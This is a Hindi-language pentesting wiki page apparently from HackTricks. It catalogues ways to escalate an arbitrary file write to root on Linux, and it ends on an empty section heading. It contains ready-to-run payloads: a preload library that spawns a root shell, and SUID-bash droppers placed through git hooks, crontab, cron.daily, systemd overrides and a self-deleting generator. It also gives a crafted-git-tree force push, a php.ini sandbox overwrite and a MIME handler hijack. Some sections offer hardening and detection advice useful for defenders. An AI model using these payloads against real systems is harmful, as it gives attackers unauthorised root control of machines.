# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>रूट तक मनमानी फ़ाइल लिखना

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` साझा ऑब्जेक्ट की एक सिस्टम-व्यापी सूची है, जिसे डायनेमिक लिंकर अन्य साझा ऑब्जेक्ट से पहले लोड करता है। सुरक्षित-निष्पादन मोड प्रीलोडिंग पर अतिरिक्त प्रतिबंध लगाता है, इसलिए `/tmp/pe.so` जैसा लाइब्रेरी पथ SUID बाइनरी के लिए कोई सार्वभौमिक तकनीक नहीं है।\
यदि आप इसे बना या संशोधित कर सकते हैं, तो इस फ़ाइल को लोड करने वाली प्रक्रिया सूचीबद्ध लाइब्रेरी को अपने अन्य साझा ऑब्जेक्ट से पहले लोड करेगी, जिससे उस प्रक्रिया के संदर्भ में कोड निष्पादन संभव होगा।<sup>[[12]](#references)</sup>

उदाहरण के लिए: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>सीमित फ़ाइल-लेखन के रूप में OCR आउटपुट

ऐसी OCR सेवा, जो कॉलर को सहेजी जाने वाली फ़ाइल का नाम चुनने देती है, पहचाने गए चित्र-पाठ को **सीमित फ़ाइल-लेखन** प्रिमिटिव में बदल सकती है। सहेजे गए बाइट पहचाना गया पाठ होते हैं, चित्र के बाइट नहीं, इसलिए सिंटैक्स की त्रुटियों के लिए OCR आउटपुट जाँचें। यदि अनुमत गंतव्य वेब से निष्पादित किया जा सकता है और `.php` फ़ाइलनाम स्वीकार करता है, तो अनुरोध किए जाने पर वह पाठ निष्पादित हो सकता है। MakeSense में, स्थानीय रूप से उपलब्ध OCR एप्लिकेशन ने पाठ को `/saved/` के अंतर्गत सहेजा; इसके बाद रूट के रूप में चल रहे PHP सर्वर ने सहेजी गई फ़ाइल को रूट के रूप में निष्पादित किया। लेखन उसी डायरेक्टरी तक सीमित था; पथ ट्रैवर्सल का कोई प्रमाण नहीं मिला।<sup>[[37]](#references)</sup>

निष्पादन पर मिलने वाला विशेषाधिकार **PHP सेवा देने वाली प्रक्रिया** का होता है, OCR लेखक का अपने-आप नहीं। गंतव्य की निष्पादन मैपिंग और रनटाइम पहचान की पुष्टि करें; यदि OCR लेखक रूट के रूप में चलता हो, लेकिन वेब सर्वर गैर-विशेषाधिकार प्राप्त हो, तो PHP रूट के रूप में नहीं चलेगा।<sup>[[37]](#references)</sup> सीधे [वेब-रूट अपलोड पैटर्न](../../pentesting-web/file-upload/) से तुलना करें।

### <span class="translation-source-anchor" id="git-hooks"></span>Git हुक

**Git हुक** निष्पादन योग्य स्क्रिप्ट होते हैं, जो रिपॉज़िटरी में कमिट और मर्ज जैसी घटनाओं पर चलती हैं। यदि कोई **विशेषाधिकार प्राप्त स्क्रिप्ट या उपयोगकर्ता** ये क्रियाएँ करता है और हमलावर **`.git` फ़ोल्डर में लिख सकता है**, तो हुक का इस्तेमाल **विशेषाधिकार-वृद्धि** के लिए किया जा सकता है।<sup>[[13]](#references)</sup>

उदाहरण के लिए, किसी Git रिपॉज़िटरी में **स्क्रिप्ट बनाना** संभव है, जो **`.git/hooks`** में रखी जाए और हर नया कमिट बनने पर निष्पादित हो:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>विशेषाधिकार प्राप्त Git ट्री एक्सपोर्ट में पथ ट्रैवर्सल

विशेषाधिकार प्राप्त सिंक्रोनाइज़र चेकआउट से बचने के लिए हमलावर के नियंत्रण वाले रिपॉज़िटरी की प्रविष्टियाँ `git ls-tree` से गिन सकता है, हर ब्लॉब को `git cat-file` से पढ़ सकता है, रिपोर्ट किए गए पथनाम को स्टेजिंग डायरेक्टरी के साथ जोड़ सकता है और फ़ाइल स्वयं लिख सकता है। जब यह `-c safe.directory=*` (अलग मालिक वाले रिपॉज़िटरी के लिए Git की सुरक्षा जाँच बंद करना) को गंतव्य के भीतर पथ सीमित करने वाली जाँच के अभाव के साथ जोड़ता है, तो यह **सिंक्रोनाइज़र के विशेषाधिकारों के साथ मनमानी फ़ाइल लिखने** का रास्ता बन जाता है। निरपेक्ष ट्री-प्रविष्टि नाम मिलने पर Python का `os.path.join(stage, name)`, `stage` को छोड़ देता है; फ़ाइल सिस्टम द्वारा हल किए जाने पर `../` वाला सापेक्ष नाम निर्धारित पथ से बाहर निकल जाता है। चूँकि एप्लिकेशन Git से चेकआउट करवाने के बजाय कच्चे ट्री को स्वयं फ़ाइलों के रूप में लिखता है, इसलिए चेकआउट के समय पथनाम अस्वीकृत किए जाने से लक्ष्य सुरक्षित नहीं होता।<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

रूट सेवाओं, टाइमर, डिप्लॉयमेंट एजेंटों, टेम्पलेट इम्पोर्टर और बैकअप/रीस्टोर जॉब में इस तरह के कोड पर ध्यान दें:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

ट्री प्रविष्टि को इस तरह एन्कोड किया जाता है`<mode> SP <name> NUL <raw object ID>`। `git hash-object --literally` विकल्प जानबूझकर ऐसे ऑब्जेक्ट डेटा की अनुमति देता है जिसे सामान्य पार्सिंग या `git fsck` अस्वीकार कर सकता है, इसलिए एक अस्थायी क्लोन ऐसा ट्री बना सकता है जिसका फ़ाइलनाम एक निरपेक्ष गंतव्य हो। यह उदाहरण क्रॉन-फ़ाइल ब्लॉब बनाता है, तैयार किए गए ट्री को कमिट में लपेटता है और एक ब्रांच को उस पर ले जाता है; शोषण के लिए अब भी उस रिपॉज़िटरी को अपडेट करने की अनुमति आवश्यक है जिसका उपयोग विशेषाधिकार-प्राप्त जॉब करता है, साथ ही ऐसा Git सर्वर भी चाहिए जो विकृत ऑब्जेक्ट स्वीकार करे।<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

सुरक्षा सुदृढ़ीकरण में रिपॉज़िटरी ग्रहण करने और अंतिम फ़ाइल सिस्टम ऑपरेशन—दोनों को शामिल करना चाहिए:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- `safe.directory=*` की जगह उन सटीक रिपॉज़िटरी का उपयोग करें जिन पर सेवा को भरोसा करना चाहिए, और जहाँ संभव हो, रिपॉज़िटरी प्रोसेसिंग को रूट विशेषाधिकारों के बिना चलाएँ।
- सामग्री लिखने से पहले निरपेक्ष नामों और किसी भी `.` या `..` घटक को अस्वीकार करें। पथ जोड़ने के बाद उसे कैननिकल रूप में बदलें और सत्यापित करें कि गंतव्य निर्धारित रूट के भीतर ही है।
- जाँच के बाद फ़ाइल खोलने तक के सिमलिंक रेस से बचें: किसी भरोसेमंद डायरेक्टरी डिस्क्रिप्टर के सापेक्ष फ़ाइल खोलें और Linux पर, हमलावर-नियंत्रित पथों के लिए `openat2()` के साथ `RESOLVE_BENEATH` और `RESOLVE_NO_SYMLINKS` का उपयोग करें।
- प्लंबिंग आउटपुट से चेकआउट को दोबारा लागू करने के बजाय, पृथक डायरेक्टरी में सामान्य चेकआउट को प्राथमिकता दें। यदि रॉ-ऑब्जेक्ट ग्रहण करना आवश्यक हो, तो `receive.fsckObjects=true` जैसी रिसीव-साइड वैलिडेशन सक्षम करें; तैयार किए गए ट्री को अस्वीकार करने के लिए आवश्यक पथनाम-संबंधी `receive.fsck.*` निष्कर्षों की जाँच को कम न करें।

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>विशेषाधिकार-प्राप्त कॉन्फ़िगरेशन परिनियोजन

कुछ प्रबंधन सेवाएँ वांछित सिस्टम स्थिति को कॉन्फ़िगरेशन फ़ाइल में संग्रहीत करती हैं और बाद में उसे उन्नत विशेषाधिकारों के साथ परिनियोजित करती हैं। उदाहरण के लिए, [openmediavault अपना कॉन्फ़िगरेशन `/etc/openmediavault/config.xml` में संग्रहीत करता है](https://docs.openmediavault.org/en/7.x/faq.html), और उसका [RPC इंटरफ़ेस](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) सेवा में बदलाव लागू कर सकता है। यदि कम विशेषाधिकार वाला कोई खाता उस फ़ाइल को लिख या बदल सकता है, तो जाँचें कि क्या वह अधिकृत परिनियोजन का अनुरोध भी कर सकता है और क्या चुना गया मॉड्यूल बदले गए फ़ील्ड का उपयोग रूट के रूप में करता है। SSH खाता कुंजियों, निर्धारित कमांडों और पैकेज इंस्टॉलेशन—इन सभी की पूर्वापेक्षाएँ अलग-अलग हैं; केवल फ़ाइल का मौजूद होना या XML फ़ाइल का लिखने योग्य होना इनमें से किसी बात को साबित नहीं करता। गणना के दौरान कॉन्फ़िगरेशन में बदलाव किए या कोई लागू करने की कार्रवाई किए बिना, फ़ाइल और मूल डायरेक्टरी की अनुमतियाँ, कॉलर के समूह और RPC प्राधिकरण, इंस्टॉल किया गया संस्करण तथा वास्तविक उपभोक्ता जाँचें।

`/etc/fail2ban/action.d/` में मौजूद Fail2Ban एक्शन परिभाषाएँ विशेषाधिकार-प्राप्त कॉन्फ़िगरेशन की एक अन्य सीमा हैं। जो उपयोगकर्ता उस डायरेक्टरी में लिख और खोज सकता है, वह किसी एक्शन परिभाषा को बदलने या ओवरराइड जोड़ने में सक्षम हो सकता है, लेकिन केवल डायरेक्टरी अनुमतियाँ कोड निष्पादन साबित नहीं करतीं। पुष्टि करें कि कोई सक्षम जेल वास्तव में प्रभावित एक्शन चुनती है, Fail2Ban सेवा उसे उच्च विशेषाधिकारों के साथ निष्पादित करती है, और अधिकृत री-लोड/रीस्टार्ट के बाद उससे मेल खाने वाली बैन घटना होगी। Fail2Ban को रीस्टार्ट करने की असंबंधित sudo अनुमति तभी प्रासंगिक है जब वह ठीक उसी सेवा इनवोकेशन पर लागू हो और बदली हुई परिभाषा लोड हो। [Fail2Ban का एक्शन कॉन्फ़िगरेशन](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) एक्शन-डायरेक्टरी और जेल के संबंध का दस्तावेज़ देता है; उसका [नमूना एक्शन](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) दिखाता है कि बैन लगने पर `actionban` सेवा-उपयोगकर्ता के अधिकारों के साथ चलता है। गणना के दौरान एक्शन बदले या बैन ट्रिगर किए बिना अनुमतियाँ और प्रभावी कॉन्फ़िगरेशन जाँचें।

एक अलग सीमा तब मौजूद होती है जब कोई सक्षम Fail2Ban जेल WHOIS से समृद्ध मेल एक्शन का उपयोग करती है। [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) में अविश्वसनीय WHOIS टेक्स्ट को GNU mailutils `mail` में पाइप किया गया था, जिसका एस्केप प्रोसेसिंग किसी कमांड को चला सकता था। कम विशेषाधिकार वाला फ़ाइल-लेखक प्रतिक्रिया को प्रभावित कर सकता है, यदि वह **चुने गए WHOIS क्लाइंट** का सर्वर-ओवरराइड कॉन्फ़िगरेशन बदल सके; [Debian का `whois.conf(5)`](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) ऐसी ही एक फ़ाइल का दस्तावेज़ देता है, लेकिन उसका पथ और उपयोग इंस्टॉलेशन के अनुसार अलग-अलग होते हैं। प्रभावी jail/action, सेवा पहचान, वास्तविक WHOIS क्लाइंट और कॉन्फ़िग पथ, मेल कार्यान्वयन, प्रतिक्रिया नियंत्रण, तथा इंस्टॉल किए गए विक्रेता सुधार या बैकपोर्ट की समीक्षा करें। लिखने योग्य WHOIS कॉन्फ़िगरेशन फ़ाइल, Fail2Ban संस्करण या केवल मेल कार्रवाई इस पूरी कड़ी को साबित नहीं करती; निष्क्रिय गणना के दौरान किसी बाहरी सर्वर से क्वेरी करने या प्रतिबंध लगाने की प्रक्रिया शुरू करने से बचें।

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>TFTP फ़ाइल निर्माण और विशेषाधिकार प्राप्त पैकेज हुक

एक सुलभ TFTP सेवा कंटेनर या स्थानीय उपयोगकर्ता की सीमा पार कर सकती है, जब उसकी **प्रभावी** tftpd-hpa सेटिंग्स रूट के रूप में चलती हों, फ़ाइल सिस्टम के मूल को `--secure` निर्देशिका के रूप में उजागर करती हों, और `--create` सक्षम करती हों। [tftpd-hpa मैनुअल](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) फ़ाइल निर्माण और उपयोगकर्ता विकल्पों का वर्णन करता है। यह विशेषाधिकार प्राप्त कॉन्फ़िगरेशन निर्देशिका में नई फ़ाइल बनाने का एक संभावित तरीका है, जिसमें `/etc/apt/apt.conf.d/` भी शामिल है; किसी मौजूदा फ़ाइल को फिर भी बदलना संभव न हो सकता है। [APT का कॉन्फ़िगरेशन मैनुअल](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) `APT::Update::Pre-Invoke` कमांडों का दस्तावेज़ देता है। रूट के रूप में चलने वाला `apt update` उच्च विशेषाधिकार वाला उपभोक्ता **केवल तभी** बन सकता है, जब वह नई कॉन्फ़िगरेशन फ़ाइल पढ़े। चल रहे डेमॉन के वास्तविक आर्ग्युमेंट और पहचान, नेटवर्क की पहुँच और फ़िल्टरिंग, लक्ष्य निर्देशिका की फ़ाइल-निर्माण नीति, APT के प्रभावी कॉन्फ़िगरेशन दायरे, और बाद में होने वाले किसी विशेषाधिकार प्राप्त invocation की पुष्टि करें। केवल डिफ़ॉल्ट फ़ाइल, लिखने योग्य लक्ष्य निर्देशिका या निर्धारित APT कमांड से पूरा रास्ता साबित नहीं होता। निष्क्रिय प्रारंभिक जाँच में केवल सीमित स्थानीय कॉन्फ़िगरेशन और मेटाडेटा पढ़ें; कोई फ़ाइल अपलोड न करें और APT न चलाएँ।

### <span class="translation-source-anchor" id="cron--time-files"></span>Cron और टाइमर फ़ाइलें

यदि आप **रूट द्वारा चलाए जाने वाले cron-संबंधित फ़ाइलों में लिख सकते हैं**, तो आम तौर पर अगली बार जॉब चलने पर कोड निष्पादन प्राप्त कर सकते हैं। दिलचस्प लक्ष्य शामिल हैं:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- `/var/spool/cron/` या `/var/spool/cron/crontabs/` में रूट का अपना crontab
- `systemd` टाइमर और उनके द्वारा शुरू की जाने वाली सेवाएँ

त्वरित जाँच:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

दुरुपयोग के सामान्य तरीके:

- `/etc/crontab` या `/etc/cron.d/` की किसी फ़ाइल में **रूट का नया cron जॉब जोड़ें**
- `run-parts` द्वारा पहले से चलाए जाने वाले किसी स्क्रिप्ट को **बदलें**
- लॉन्च की जाने वाली स्क्रिप्ट या बाइनरी में बदलाव करके **मौजूदा टाइमर के लक्ष्य में बैकडोर डालें**

न्यूनतम cron पेलोड का उदाहरण:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

यदि आप केवल `run-parts` द्वारा उपयोग की जाने वाली cron निर्देशिका के भीतर लिख सकते हैं, तो वहाँ एक निष्पादन योग्य फ़ाइल रखें:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts` आम तौर पर उन फ़ाइलनामों को अनदेखा करता है जिनमें बिंदु हों, इसलिए `backup.sh` के बजाय `backup` जैसे नाम चुनें।<sup>[[15]](#references)</sup>
- कुछ सिस्टम पारंपरिक cron के बजाय `systemd` टाइमर का उपयोग करते हैं, लेकिन दुरुपयोग का विचार वही है: **जिसे रूट बाद में चलाएगा, उसमें बदलाव करें**।<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>सर्विस और सॉकेट फ़ाइलें

यदि आप **`systemd` यूनिट फ़ाइलें** या उनके द्वारा संदर्भित फ़ाइलें लिख सकते हैं, तो यूनिट को रीलोड और रीस्टार्ट करके, या सर्विस/सॉकेट सक्रियण पथ के ट्रिगर होने की प्रतीक्षा करके, आपको रूट के रूप में कोड चलाने का अवसर मिल सकता है।<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

सिस्टम यूनिट डायरेक्टरी पर लिखने और खोजने की पहुँच भी जाँचें, ACL सहित: डायरेक्टरी को पढ़ने/सूचीबद्ध करने की अनुमति न होने पर भी उपयोगकर्ता `/etc/systemd/system` में नई यूनिट बना सकता है। केवल उस पथ से कुछ शुरू नहीं होता। पुष्टि करें कि सिस्टम मैनेजर नई यूनिट लोड करेगा, कॉलर के पास उसके नाम के लिए प्रभावी रूप से रूट-स्तर की `systemctl start` या `restart` अनुमति (या कोई अन्य विशेषाधिकार-प्राप्त सक्रियण पथ) है, और सर्विस इच्छित पहचान के अंतर्गत चलती है। डिस्क पर बदली गई किसी मौजूदा लोडेड यूनिट के लिए `daemon-reload` की आवश्यकता हो सकती है; नए नाम वाली यूनिट का लोड होने का व्यवहार अलग होता है। वाइल्डकार्ड रीस्टार्ट नियम को पर्याप्त मानने से पहले sudo के सटीक आर्ग्युमेंट और अपवादों की समीक्षा करें। [systemd यूनिट खोज पथ](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) और [systemctl की लोडिंग और रीलोड की कार्यप्रणाली](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html) देखें।

ध्यान देने योग्य लक्ष्य:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- `/etc/systemd/system/<unit>.d/*.conf` में ड्रॉप-इन ओवरराइड
- `ExecStart=`, `ExecStartPre=`, `ExecStartPost=` द्वारा संदर्भित सर्विस स्क्रिप्ट/बाइनरी
- रूट सर्विस द्वारा लोड किए गए लिखने योग्य `EnvironmentFile=` पथ

त्वरित जाँच:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

दुरुपयोग के आम रास्ते:

- किसी ऐसे रूट-स्वामित्व वाली सर्विस यूनिट में `ExecStart=` को **ओवरराइट करें** , जिसमें आप बदलाव कर सकते हैं
- दुर्भावनापूर्ण `ExecStart=` वाला **ड्रॉप-इन ओवरराइड जोड़ें** और पहले पुरानी प्रविष्टि हटाएँ
- यूनिट द्वारा पहले से संदर्भित स्क्रिप्ट/बाइनरी में **बैकडोर डालें**
- सॉकेट से सक्रिय होने वाली सर्विस को **हाईजैक करें** : संबंधित `.service` फ़ाइल में बदलाव करें, जो सॉकेट को कनेक्शन मिलने पर शुरू होती है

दुर्भावनापूर्ण ओवरराइड का उदाहरण:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

सक्रियण का सामान्य प्रवाह:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

यदि आप स्वयं सर्विस रीस्टार्ट नहीं कर सकते, लेकिन सॉकेट से सक्रिय होने वाली यूनिट में बदलाव कर सकते हैं, तो रूट के रूप में बैकडोर वाली सर्विस का कोड चलवाने के लिए आपको बस **क्लाइंट कनेक्शन की प्रतीक्षा** करनी पड़ सकती है।<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>systemd जनरेटर डायरेक्टरियाँ

**सिस्टम जनरेटर** ऐसे निष्पादन योग्य प्रोग्राम होते हैं जिन्हें सिस्टम मैनेजर यूनिट फ़ाइलें लोड करने से पहले, बूट के दौरान और कॉन्फ़िगरेशन रीलोड के समय चलाता है। इसलिए, सिस्टम-जनरेटर डायरेक्टरी (या किसी मौजूदा निष्पादन योग्य जनरेटर) पर लिखने की पहुँच रूट के रूप में कोड चलाने का सीधा तरीका है, जिसे अक्सर नज़रअंदाज़ कर दिया जाता है, क्योंकि ऑडिट में केवल `*.service` और `*.timer` फ़ाइलें जाँची जाती हैं।<sup>[[35]](#references)[[36]](#references)</sup>

सामान्य खोज क्रम है `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/`, और `/usr/lib/systemd/system-generators/` (कुछ वितरण `/usr` मर्ज के माध्यम से `/lib/systemd/system-generators/` उपलब्ध कराते हैं)। पहले वाली निर्देशिका में समान नाम वाला निष्पादन योग्य बाद वाले को छिपा देता है। इन **इनपुट निष्पादन योग्य निर्देशिकाओं** को `/run/systemd/generator`, `/run/systemd/generator.early`, और `/run/systemd/generator.late` के साथ भ्रमित न करें; इनमें जनरेटर द्वारा निर्मित अस्थायी यूनिट आउटपुट होता है।<sup>[[35]](#references)</sup>

त्वरित जाँच:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

नए बनाए गए जनरेटर में निष्पादन योग्य बिट सेट होना चाहिए। यदि लिखने की सुविधा बाइट नियंत्रित करती है, लेकिन मोड नहीं, तो पहले से निष्पादन योग्य जनरेटर को लक्ष्य बनाएँ; उसे वहीं पर ट्रंकेट करने से सामान्यतः उसका मेटाडेटा बना रहता है। यदि निर्देशिका स्वयं लिखने योग्य है, तो नई प्रविष्टि बनाएँ और उसे निष्पादन योग्य चिह्नित करें।<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

**सिस्टम** मैनेजर पर `systemctl daemon-reload` चलाने के लिए उचित प्राधिकरण आवश्यक है, लेकिन इससे हर सिस्टम जनरेटर फिर से चलता है; अन्यथा किसी विशेषाधिकार-प्राप्त रीलोड, पैकेज कार्रवाई या रीबूट की प्रतीक्षा करें। `~/.config/systemd/user-generators/` जैसी उपयोगकर्ता-जनरेटर निर्देशिकाएँ उपयोगकर्ता मैनेजर के अंतर्गत चलती हैं और अपने आप में रूट पहुँच **नहीं** देतीं।<sup>[[35]](#references)</sup>

सुरक्षा मज़बूत करने और संदिग्ध गतिविधि खोजने के लिए, केवल अंतिम मोड बिट्स नहीं, बल्कि हर पथ घटक और ACL की जाँच करें; जनरेटर के हैश और पैकेज स्वामित्व का आधार-रिकॉर्ड रखें; और सभी सिस्टम-जनरेटर इनपुट निर्देशिकाओं में निर्माण, नाम बदलने, सामग्री या अनुमतियों में बदलाव पर अलर्ट दें। लिखने की गतिविधि की निगरानी ज़रूरी है, क्योंकि एक बार चलने वाला जनरेटर निष्पादन के बाद स्वयं को हटा सकता है, जबकि अगली बार रीलोड होने पर `/run/systemd/generator*` के अंतर्गत जनरेट किया गया यूनिट ट्री फिर से बनाया जाता है।<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>विशेषाधिकार-प्राप्त PHP सैंडबॉक्स द्वारा इस्तेमाल की जाने वाली प्रतिबंधात्मक `php.ini` फ़ाइल को अधिलेखित करना

कुछ कस्टम डेमन उपयोगकर्ता द्वारा दिया गया PHP कोड, प्रतिबंधात्मक **`php.ini`** के साथ `php` चलाकर मान्य करते हैं (उदाहरण के लिए, `disable_functions=exec,system,...`)। यदि सैंडबॉक्स किए गए कोड में अब भी **लिखने की कोई सुविधा** (जैसे `file_put_contents`) मौजूद है और आप डेमन द्वारा इस्तेमाल किए गए **सटीक `php.ini` पथ** तक पहुँच सकते हैं, तो प्रतिबंध हटाने के लिए आप **उस कॉन्फ़िगरेशन को अधिलेखित** कर सकते हैं, और फिर ऐसा दूसरा पेलोड भेज सकते हैं जो उन्नत विशेषाधिकारों के साथ चलता है।<sup>[[2]](#references)</sup>

आम तौर पर यह क्रम होता है:

1. पहला पेलोड सैंडबॉक्स कॉन्फ़िगरेशन को अधिलेखित करता है।
2. खतरनाक फ़ंक्शन फिर से सक्षम होने के बाद दूसरा पेलोड कोड चलाता है।

न्यूनतम उदाहरण (डेमन द्वारा इस्तेमाल किया गया पथ बदलें):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

यदि डेमन रूट के रूप में चलता है (या रूट-स्वामित्व वाले पथों से सत्यापन करता है), तो दूसरे निष्पादन से रूट संदर्भ मिलता है। जब सैंडबॉक्स किया गया रनटाइम अब भी फ़ाइलें लिख सकता हो, तो यह मूलतः **कॉन्फ़िगरेशन अधिलेखन के ज़रिए विशेषाधिकार वृद्धि** है।

### binfmt_misc

`binfmt_misc` पंजीकरणों को `/proc/sys/fs/binfmt_misc` के अंतर्गत उपलब्ध कराता है; हर पंजीकरण एक फ़ाइल-प्रकार पैटर्न को एक इंटरप्रेटर से जोड़ता है। विशेषाधिकार पर प्रभाव इस बात पर निर्भर करता है कि पंजीकरण कौन बदल सकता है और बाद में कौन-सी प्रक्रिया मेल खाने वाली फ़ाइल चलाती है; इसलिए इसे विशेषाधिकार-वृद्धि का रास्ता मानने से पहले इन आवश्यकताओं की पुष्टि करें।<sup>[[21]](#references)</sup>

`CAP_DAC_OVERRIDE` वाला निष्पादन योग्य हेल्पर एक अलग पंजीकरण रास्ता हो सकता है, यदि वह कॉलर द्वारा नियंत्रित डेटा स्वीकार करके उसे `/proc/sys/fs/binfmt_misc/register` में लिखता हो—भले ही कॉलर उस नोड में सीधे न लिख सके। गणना करते समय उसे चलाए बिना हेल्पर के इनपुट और लिखने के व्यवहार की समीक्षा करें। यदि किसी पंजीकृत नियम में `C` फ़्लैग का उपयोग होता है, तो इंटरप्रेटर को मेल खाए गए बाइनरी पर आधारित क्रेडेंशियल मिलते हैं; इसलिए रूट-स्वामित्व वाला SUID मिलान कॉलर-नियंत्रित इंटरप्रेटर को रूट के रूप में चला सकता है। `binfmt_misc` माउंट और पंजीकरण नीति, हेल्पर की प्रभावी क्षमता, सटीक नियम और इंटरप्रेटर पथ, निष्पादन योग्य SUID लक्ष्य, तथा `no_new_privs` या `nosuid` माउंट द्वारा SUID संक्रमण रोके जाने की स्थिति की पुष्टि करें। केवल कोई क्षमता बिट या एम्बेडेड पथ स्ट्रिंग समीक्षा के लिए एक सुराग है।<sup>[[21]](#references)</sup> SUID दमन की स्थितियों के लिए [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) देखें।

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>स्कीमा हैंडलर (जैसे http: या https:) को ओवरराइट करें

डेस्कटॉप परिवेश URI स्कीम के लिए एप्लिकेशन चुनने हेतु MIME संबद्धताओं और डेस्कटॉप प्रविष्टियों का उपयोग करते हैं; जो हमलावर प्रासंगिक प्रति-उपयोगकर्ता कॉन्फ़िगरेशन और डेस्कटॉप-प्रविष्टि निर्देशिकाओं में लिख सकता है, वह इन स्कीम को अपने नियंत्रण वाले लॉन्चर पर रीडायरेक्ट कर सकता है। HTTP और HTTPS URL हैंडलर को किसी दुर्भावनापूर्ण फ़ाइल की ओर इंगित करने के लिए `$HOME/.config/mimeapps.list` फ़ाइल में बदलाव करके (उदाहरण के लिए, `x-scheme-handler/http=evil.desktop` और `x-scheme-handler/https=evil.desktop`), उपयोगकर्ता द्वारा क्लिक करने पर वह डेस्कटॉप प्रविष्टि सक्रिय हो सकती है।<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>रूट द्वारा उपयोगकर्ता-लिखने योग्य स्क्रिप्ट/बाइनरी चलाना

